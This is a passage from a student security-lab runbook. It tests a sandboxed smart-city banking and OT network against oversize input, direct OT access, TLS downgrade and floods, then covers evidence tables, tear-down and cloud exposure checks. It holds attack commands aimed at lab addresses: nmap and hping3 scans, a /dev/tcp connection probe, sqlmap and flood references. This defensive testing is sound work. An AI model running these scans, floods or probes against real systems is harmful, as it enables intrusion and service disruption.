| E4d command | Oversize and malformed input: `head -c 5000 /dev/zero \| tr '\0' a \| curl -s $CA -X POST $B/api/pay -H "$J" -H "Authorization: Bearer $TOKEN" --data-binary @-` ; a body of 10 nested arrays `[[[[[[[[[[1]]]]]]]]]]`. |
| Expected | `413 {"error":"body_too_large"}` for the 5000-byte body; `400 {"error":"bad_json"}` for depth over 8. Scripted: `attack-run.sh oversize-body`. |
| Artefacts | pcap: WAN capture (connection count and sizes; `tcp.len > 4096` never answered with 200). Log: banking rejection lines, no SQL text in them. Audit: index unchanged. sqlmap: `sqlmap-out/10.50.10.2/log`. |
| Screenshot | **S-46** sqlmap final lines; **S-47** the `400`/`413` answers. |

### E5. Direct connection to the OT and other internal zones

| | |
|---|---|
| Command | `sudo nmap -sS -Pn -p 9443,9444 --reason 10.50.40.2` ; `curl -m 5 -sk https://10.50.40.2:9444/` ; `sudo timeout 20 hping3 -S -c 20 -p 9444 10.50.40.2` ; the same for 10.50.30.2:9100 and 10.50.50.2:9701. |
| Expected | `filtered`, timeout, 100 % packet loss. |
| From the sandbox | `sudo network/sandbox-run.sh exec crypto -- /usr/bin/timeout 3 /usr/bin/bash -c 'exec 3<>/dev/tcp/10.50.40.2/9444'; echo "exit $?"` Expected `exit 124`: code running as the crypto service, in its namespace, cannot open a connection to the city. Scripted, with the sandbox's own TLS certificate and with forged metric datagrams: `sudo network/attack-run.sh crypto-to-city` and `crypto-forged-metrics`. |
| Artefacts | pcap: on `-wan.pcap` the SYNs and their retransmissions from 10.50.0.50, on `-ot.pcap` no packet from 10.50.0.50 or 10.50.30.2. Kernel log: `sc-drop-wan:` and `sc-drop-sandbox-ot:` lines. Counters: `cnt_drop_wan`, `cnt_drop_sandbox_ot` before and after. Audit: unchanged (nothing reached the city). |
| Screenshot | **S-48** the two captures side by side; **S-49** the counters. |

### E6. Transport downgrade

| | |
|---|---|
| Command | `openssl s_client -connect 10.50.10.2:8443 -tls1_2 </dev/null` ; `openssl s_client -connect 10.50.10.2:8443 -tls1_3 -CAfile ca.pem </dev/null \| grep -E 'Protocol\|Verify'` |
| Expected | TLS 1.2: handshake failure, alert `protocol_version`. This alert is sent before any key exists, so it is readable in the capture (filter `tls.record.content_type == 21`). TLS 1.3: `Verify return code: 0 (ok)`. |
| Screenshot | **S-50** Wireshark showing the alert record. |

---

## 4. Wireshark filters and screenshots per capture

`network/capture.sh filters` prints the full list. The two screenshots to take for every capture
that goes into the report: Statistics, Conversations (TCP tab, sorted by packets) and Statistics,
I/O Graphs with the scenario's filter (1 s interval).

## 5. Reading the evidence

| Question | Where the answer is |
|---|---|
| Was the flood really sent? | `-wan.pcap` SYN rate; `capinfos` packet rate |
| How much of it reached banking? | `-dmz.pcap` SYN rate; hardened: the drop counters |
| Which rule dropped it? | `-counters-after.txt` minus `-counters-before.txt`; `-kernel.txt` |
| Did the priority band carry the override traffic? | `-tc.txt`: bytes and packets of class `10:1` on `rt-ot`; `tcp.port == 9444` on `-ot.pcap` |
| Was anything queued or dropped at the bottleneck? | `-tc.txt`: `backlog`, `dropped`, `overlimits` per qdisc |
| Emergency Override availability | probe `SUMMARY` line and `$RUN-emergency.csv`: successes / attempts inside the 120 s window (1200 attempts; at most 6 may fail for 99.5 %) |
| Telemetry availability | `$RUN-metrics.csv`, column `telemetry_avail_pct`, row at the end of the attack window (monitor's own 10 Hz probe, 120 s window) |
| Legitimate latency and rejections | `$RUN-load.txt` (LoadClient summary as `key=value` lines: per flow sent, ok, p50, p95, p99; offered and successful rate; error rate; refused 429/503; pending) or Locust `_stats.csv` and its status table |
| Was the audit trail intact afterwards? | `sudo network/attack-run.sh audit-tamper` (verifies a copy of `run/city/audit.log` against `run/monitor/witness/`) |

## 6. Tear-down

```
sudo network/sandbox-run.sh cleanup            # stops units, clears chattr +a, returns run/ to you
virsh shutdown kali                            # or power the VM off; its NIC leaves the bridge
sudo network/netns-down.sh                     # namespaces, bridge, route, guard table, sysctl
rm -r evidence/phase6/raw/wan-client           # the copy of the demo passwords
```

Expected last lines: `namespaces left: none`, `bridge sc-wan: removed`. If the VM's NIC is still
attached, the bridge is kept (down, no host address) together with the guard table; detach the
NIC and run `netns-down.sh` again. The `sc-*` users stay until
`sudo network/sandbox-run.sh cleanup --remove-users`.

## 7. Results table template

One row per run; the median row per condition is computed from the three runs. Latency columns
are for fiat EV charging (the primary benchmark of spec 8.1); keep a second copy of the table for
"all flows". Do not fill a cell with an estimate.

| Scenario | Profile | Run | Offered rate (req/s) | Successful throughput (req/s) | p50 (ms) | p95 (ms) | p99 (ms) | Error rate (%) | Legit rejections 429+503 (%) | Emergency availability (%) | Telemetry availability (%) | SYN/s at WAN | SYN/s at DMZ |
|---|---|---|---|---|---|---|---|---|---|---|---|---|---|
| normal | baseline | 1 | | | | | | | | | | | |
| normal | baseline | 2 | | | | | | | | | | | |
| normal | baseline | 3 | | | | | | | | | | | |
| normal | baseline | median | | | | | | | | | | | |
| normal | hardened | 1 | | | | | | | | | | | |
| normal | hardened | 2 | | | | | | | | | | | |
| normal | hardened | 3 | | | | | | | | | | | |
| normal | hardened | median | | | | | | | | | | | |
| synflood | baseline | 1 | | | | | | | | | | | |
| synflood | baseline | 2 | | | | | | | | | | | |
| synflood | baseline | 3 | | | | | | | | | | | |
| synflood | baseline | median | | | | | | | | | | | |
| synflood | hardened | 1 | | | | | | | | | | | |
| synflood | hardened | 2 | | | | | | | | | | | |
| synflood | hardened | 3 | | | | | | | | | | | |
| synflood | hardened | median | | | | | | | | | | | |
| udpflood | baseline | 1 to 3, median | | | | | | | | | | | |
| udpflood | hardened | 1 to 3, median | | | | | | | | | | | |
| httpflood | baseline | 1 to 3, median | | | | | | | | | | | |
| httpflood | hardened | 1 to 3, median | | | | | | | | | | | |
| combined | baseline | 1 to 3, median | | | | | | | | | | | |
| combined | hardened | 1 to 3, median | | | | | | | | | | | |

(Expand the last six lines to four rows each, as for `normal` and `synflood`.)

Per-run attack figures, second table:

| Run | Attack tool and command | Attack rate measured (packets/s or req/s) | Dropped by `cnt_drop_syn_source` | `cnt_drop_conn_limit` | `cnt_drop_syn_global` | `cnt_drop_spoof` | `cnt_drop_wan` | Conntrack entries at end | tc class 10:1 packets / drops | tc class 10:3 packets / drops |
|---|---|---|---|---|---|---|---|---|---|---|
| | | | | | | | | | | |

Exploit table:

| Case | Command (short) | Observed result | pcap file | Log line (time, text) | Audit index / record | Blocked at layer |
|---|---|---|---|---|---|---|
| E1a | | | | | | |
| ... | | | | | | |

---

## 8. Cloud / VM deployment (brief Task 1.B): deploy and observe, no flooding

Provider-independent. Any small Linux VM with a public IPv4 address works (2 vCPU, 4 GB,
Debian 12 or Ubuntu 24.04). The cloud VM shows deployment and exposure; all flood and exploit
measurements stay in the local lab.

1. **Provider firewall first, VM second.** Inbound rules of the security group / cloud firewall:
   tcp 22 from your own public address only; tcp 8443 from your own public address (or from
   anywhere for the duration of the observation); nothing else. Screenshot **S-60** of the rule
   list.
2. **Install and copy.**
   ```
   sudo apt update && sudo apt install -y openjdk-21-jdk-headless nftables iproute2 curl unzip
   scp studentID_fullName.zip user@<VM>:      # then unzip on the VM
   ./build.sh && ./run.sh provision
   ```
3. **Start the same netns profile, published on the VM's public interface** (`ip -br addr` shows
   its name, for example `eth0` or `ens3`). A 2-core VM cannot use the 12-core CPU layout, so the
   CPU sets are overridden:
   ```
   sudo network/netns-up.sh --profile hardened --residents 0 --publish eth0
   sudo network/sandbox-run.sh prepare
   sudo SC_CPUS_CITY=0 SC_CPUS_EMERGENCY=0 SC_CPUS_BANKING=1 SC_CPUS_CRYPTO=1 SC_CPUS_MONITOR=1 \
        network/sandbox-run.sh all hardened
   sudo network/verify-isolation.sh
   ```
   What `--publish` does, and why. The host translates only the destination (tcp 8443 on the
   public interface to 10.50.10.2:8443). The client's source address is **kept**: there is no
   source NAT. A first version rewrote the source to 10.50.0.254; that made every Internet client
   look like one source, so the router's per-source SYN meter and connection limit and banking's
   per-address token bucket would have throttled all clients together, and one abusive client
   could have locked everyone out. To keep the address, three things are added in this mode only:
   the router gets a default route back through the host (which undoes the translation on the
   replies); the router's rule set accepts sources outside 10.50.0.0/16 on its WAN side for
   banking:8443 and nothing else (set `publish_dst` in `nftables-hardened.nft`, filled by the
   script, empty in the local lab); the host forwards, and its guard table passes only this
   translated flow and its replies. The design is provider-independent: it needs nothing from the
   provider but a public address on the VM.

   Limits to state in the report:
   - The lab still cannot open connections to the Internet (router flow table and host guard),
     but in this mode the router does have a default route; the guard table is therefore
     mandatory and `--publish` refuses `--no-host-guard`.
   - `--publish` is refused with the baseline profile: an undefended service is never exposed.
   - Clients behind one carrier-grade NAT share an address and so share one per-source budget.
   - The per-source sets hold 65 536 addresses. If more sources than that are active within a
     minute, further sources are no longer metered individually and only the global limit
     (300 new connections/s) applies to them.
   - IPv4 only; fragmented packets are dropped by the router.
   - Running `netns-up.sh` again without `--publish` removes the publication (DNAT table, host
     forwarding switch, router default route); a set-up that fails half-way removes it too.
4. **Check from your own machine** (the certificate names 10.50.10.2, so the name is kept and
   only the connection is redirected):
   ```
   curl --cacert ca.pem --connect-to 10.50.10.2:8443:<VM public IP>:8443 https://10.50.10.2:8443/api/balance
   ```
   Expected: `401` with a JSON error. Then one login and one payment as in section 3.
5. **Observe the exposure, against your own VM only, from your own machine only:**
   ```
   nmap -Pn -sS -sV -p- --reason <VM public IP>
   nmap -Pn --script ssl-enum-ciphers -p 8443 <VM public IP>
   ```
   Expected: 22 (from your address) and 8443 open, everything else filtered; TLS 1.3 only.
   Check the provider's acceptable-use policy on scanning your own instance first. **No hping3,
   no Locust flood, no sqlmap against the cloud VM.**
6. **Observe the risks of being public** for 24 hours, without doing anything:
   ```
   sudo ip netns exec sc-router nft list counters table inet sc_filter
   sudo network/sandbox-run.sh logs banking --since -24h | grep -c ' 4[0-9][0-9] '
   sudo journalctl -u ssh --since -24h | grep -c 'Failed\|Invalid'
   ```
   Record: number of unsolicited connections to 8443 and their rejections, number of SSH login
   attempts if 22 was open to the world at any time, and what the provider firewall log shows for
   the closed ports. These are the "observed risks" of Task 1.B: background scanning starts within
   minutes of a public address being assigned, and the only reachable surface is the TLS API.
   Screenshots **S-61** nmap from outside, **S-62** counters and log counts after 24 h.
   Also record the per-source evidence that only the cloud mode can give:
   `sudo ip netns exec sc-router nft list set inet sc_filter wan_syn_meter` lists the real client
   addresses that were metered.
7. **Remove.** `sudo network/sandbox-run.sh cleanup; sudo network/netns-down.sh`, then delete the
   VM and its disk, and screenshot the empty instance list (**S-63**).

Cloud observation table:

| Item | Value |
|---|---|
| Provider, region, instance type, OS image | |
| Public address (last octet masked in the report) | |
| Provider firewall rules | |
| Ports open from outside (nmap) | |
| TLS versions and cipher suites offered | |
| Unsolicited connections to 8443 in 24 h / rejected | |
| SSH login attempts in 24 h | |
| Observation period (UTC) | |

---

## 9. What was verified before hand-over, and what was not

Verified without root on the development host (2026-12-24, kernel 6.12, nftables 1.1.7,
iproute2 7.3, systemd 262, OpenJDK 27):

- `bash -n` and shellcheck on every script; `nft -c` on the four rule files; every `--dry-run`
  read; `scripts/check-config-keys.sh` (four profile files, 73 identical keys).
- `network/rehearse-rootless.sh`, inside an unprivileged user and network namespace: both
  profiles build and pass 39 of 39 network checks, a second run is idempotent, profile switching
  works, a set-up that fails half-way leaves forwarding off and the bridge down, the guard is
  loaded before the bridge and the rule set before the router links, `sandbox-run.sh` refuses to
  start without the rule set, the published port keeps client addresses and is removed by the
  next run, a teardown with a foreign bridge port keeps the guard, nothing is left behind.
- `network/rehearse-rootless.sh e2e`, in the same kind of namespace, with the **real Java
  services** started by `ip netns exec` in their five namespaces under `config/netns.properties`:
  a login and a payment from the WAN side (200, `COMMITTED`, receipt `EXECUTED`); the network
  checks of `verify-isolation.sh` against the real listeners (permitted flows `open`); the
  availability probe from the officer station (all probes in time); telemetry and emergency
  availability present in `metrics.csv` (so the probe's metric datagrams from 10.50.20.9 pass
  flow F7); every flow F1 to F8 carried real traffic except F6, which stays inside the Safety
  LAN, and no drop counter of the router moved while the system ran normally; `LoadClient` through `sc-res` with each resident on its
  own WAN address; all 19 `AttackClient` cases `BLOCKED` from their positions.
- The per-source SYN meter, the connection limit, anti-spoofing, flag and fragment rules each
  incremented their own counter under crafted traffic.
- The property list of `sandbox-run.sh` (minus `User=` and `NetworkNamespacePath=`) was applied
  to a JVM through the user service manager; `systemd-analyze verify` accepted the unit text.
- `locustfile.py` ran both user classes against a local stub server.

Two defects found by the end-to-end rehearsal and fixed in the scripts:

- The JDK's HTTPS server looks up the host name of every client address. Inside a zone namespace
  the host's DNS resolver is unreachable, so each new connection from the WAN stalled for longer
  than `banking.headerTimeoutMs` and was reset. Every JVM started in a namespace now gets
  `-Djdk.net.hosts.file=/dev/null` (no DNS look-ups at all; `network/lib.sh`).
- The officer client does not bind a source address, so inside the Safety namespace it arrived
  from 10.50.20.2 and not from the officer station. `netns-up.sh` now makes 10.50.20.9 the
  preferred source for connections to the emergency service opened inside that namespace.

Not verified (needs root, the VM, or a real desktop):

- `sandbox-run.sh` as root: user creation, `User=`, `NetworkNamespacePath=`, `AllowedCPUs=`,
  cgroup limits, `chattr +a`, the `probe` (with `LoadCredential=`; the mechanism itself was
  checked in the user service manager), `exec` and `reset-bank` actions, parts D and E of
  `verify-isolation.sh`, the `--gui` path. The services were rehearsed without these.
- `attack-run.sh` with the systemd sandbox (rehearsed with `SC_PLAIN=1`), in particular that
  `sc-banking` and `sc-crypto` can read everything their cases need inside the sandbox view.
- `capture.sh` with a real capture (tcpdump is not installed on the development host and
  dumpcap cannot be executed inside a user namespace).
- Kernel log lines of the `log` statements (they need the host-wide `nf_log_all_netns`).
- Everything involving the Kali VM, the bridge to a hypervisor, CPU pinning and performance,
  and the cloud VM.
- The numeric limits (20 connections, 10 SYN/s, 300 SYN/s, 50 Mbit/s) are starting values. If a
  `normal` hardened run shows any `cnt_drop_conn_limit` or `cnt_drop_syn_*` count, the limit is
  too tight for the legitimate workload: raise it, record old and new value, and repeat.

Known limits of the tools in the netns profile:

- Telemetry availability is the monitor's sliding 120 s figure, not a per-probe file: the
  command-line probe can only add telemetry in the dev profile.
- `LoadClient` reaches the lab through an address translation in `sc-res`, because its
  per-resident source addresses are fixed loopback addresses. An option for a source prefix in
  `LoadClient` would remove the need for it.

## 10. Screenshot checklist, by deliverable of the brief

Tick each one when the file is in `evidence/phase6/`. "Brief" names the task that asks for it.

| Id | Screenshot | Section | Brief |
|---|---|---|---|
| S-60 | Provider firewall rule list of the cloud VM | 8 | Task 1.B (deploy in a public cloud) |
| S-61 | Nmap of your own VM from outside: 8443 only, TLS 1.3 | 8 | Task 1.B (observe the risks) |
| S-62 | Router counters, metered client addresses and log counts after 24 h | 8 | Task 1.B |
| S-63 | Instance list after deletion | 8 | Task 1.B |
| S-01 | `sandbox-run.sh status`: five units, users, namespaces, no capabilities | 0, step 6 | Task 1.B/1.C (the deployed system under test); Task 2 (compartmentalisation) |
| S-02 | Kali VM attached to `sc-wan`, CPU pinning | 0.1 | Task 1.C (deploy Kali) |
| S-05 | Legitimate login and payment with the signed receipt | 0, step 7 | Task 2 (functional prototype) |
| S-10 | Nmap `-sS -sV -p-` from Kali, baseline and hardened | 2.1 | Task 1.C (basic attacks, reconnaissance) |
| S-11 | Wireshark: SYN scan at WAN against DMZ capture | 2.1 | Task 1.C; Task 2 (packet tracing) |
| S-20 | Wireshark I/O graphs of the SYN flood, WAN and DMZ, baseline and hardened | 2.2 | Task 1.C (DDoS); Task 2 (volumetric stress test) |
| S-21 | `nft list counters` after the SYN flood | 2.2 | Task 2 (before and after defences) |
| S-22 | Dashboard during the SYN flood: p95, throughput, availability, alerts | 2.2 | Task 2; deliverable 2 (GUI with live metrics) |
| S-23 | hping3 running on Kali with its packet statistics | 2.2, 2.3 | Task 1.C |
| S-30 | Locust summary of the HTTP flood on Kali | 2.4 | Task 2 (hping3 / Locust) |
| S-31 | Dashboard during the HTTP flood, baseline and hardened | 2.4 | Task 2; deliverable 2 |
| S-32 | LoadClient summary of one `combined` run per profile (p95, refused, availability line of the probe) | 2.5 | Task 2 (p95 at most 250 ms, availability at least 99.5 %) |
| S-03, S-04 | `verify-isolation.sh`, parts A to C and D to F | 0, step 8 | Task 2 (compartmentalisation); constraint 3 |
| S-39 | `attack-run.sh all`: 19 of 19 blocked | 3 | Task 2 (trust boundary exploitation) |
| S-40, S-41 | Replay: Wireshark with replayed segments and resets; audit record `REPLAY_NONCE` | 3, E1 | Task 2 (packet replay, pcap and logs) |
| S-42, S-43 | Forged request and command: `400` answers; audit record `BAD_SIGNATURE` | 3, E2 | Task 2 (command forgery) |
| S-44, S-45 | Privilege escalation: `404`/`403`/`401` answers, `OUT_OF_SCOPE`; kernel log line and `cnt_drop_wan` | 3, E3 | Task 2 (privilege escalation) |
| S-46, S-47 | sqlmap result; injection and oversize answers (Burp Repeater or terminal) | 3, E4 | Task 2 (SQL and command injection, Burp Suite) |
| S-48, S-49 | Direct OT access: WAN and OT captures side by side; drop counters | 3, E5 | Task 2 (Nmap, Wireshark traces); constraint 3 |
| S-50 | TLS 1.2 refused: alert record in Wireshark | 3, E6 | Task 2 (transport session) |
| S-51 | `tc-qos.sh show` after a `combined` run: packets per band | 1, step 6 | Task 2 (isolated priority queues); constraint 2 |
| PT-1 to PT-12 | Packet Tracer: topology, VLANs, trunks, ACL counters, denied and permitted PDUs, QoS, port security, WLAN | `packet-tracer-spec.md` section 9 | Task 1.D |
| SB-1, SB-2 | SpotBugs report before and after the fix | `docs/report/08-static-analysis.md` | Task 2 (static analysis) |

Not covered by this runbook (other parts of the project): UML and mock-up (Task 1.A), funding
proposal and paper (Task 2.B, 2.C), the legacy DigiBank bonus.
